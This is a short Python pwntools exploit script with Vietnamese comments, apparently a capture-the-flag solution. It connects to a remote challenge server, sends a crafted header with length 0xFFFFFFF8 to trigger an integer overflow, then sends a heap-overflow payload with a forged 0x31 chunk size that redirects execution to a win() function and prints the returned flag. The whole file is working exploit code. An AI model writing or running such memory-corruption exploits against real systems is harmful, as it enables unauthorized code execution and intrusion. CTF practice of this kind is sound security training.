from pwn import *

# Tắt log thừa
context.log_level = 'info'

# 1. Lấy địa chỉ win() thật từ file đã được chèn code ẩn
exe = ELF('./out')
win_addr = exe.sym['win']
log.success(f"Địa chỉ win() chuẩn xác 100%: {hex(win_addr)}")

# 2. Kết nối Server
p = remote('nc.umbccd.net', 8929)

# 3. Kích hoạt Integer Overflow (d_len = 0xFFFFFFF8)
header = p32(0x564d576e) + p32(0) + p32(0xFFFFFFF8)
p.send(header)

# 4. Payload Heap Overflow (giữ 0x31 để lừa Glibc)
payload = b'A' * 56 + p64(0x31) + p64(win_addr)
p.send(payload)

# Ngắt fread
p.shutdown("send")

# 5. Lấy cờ!
print("\n[🎉] KẾT QUẢ TỪ SERVER:")
print(p.recvall(timeout=3).decode('utf-8', errors='ignore'))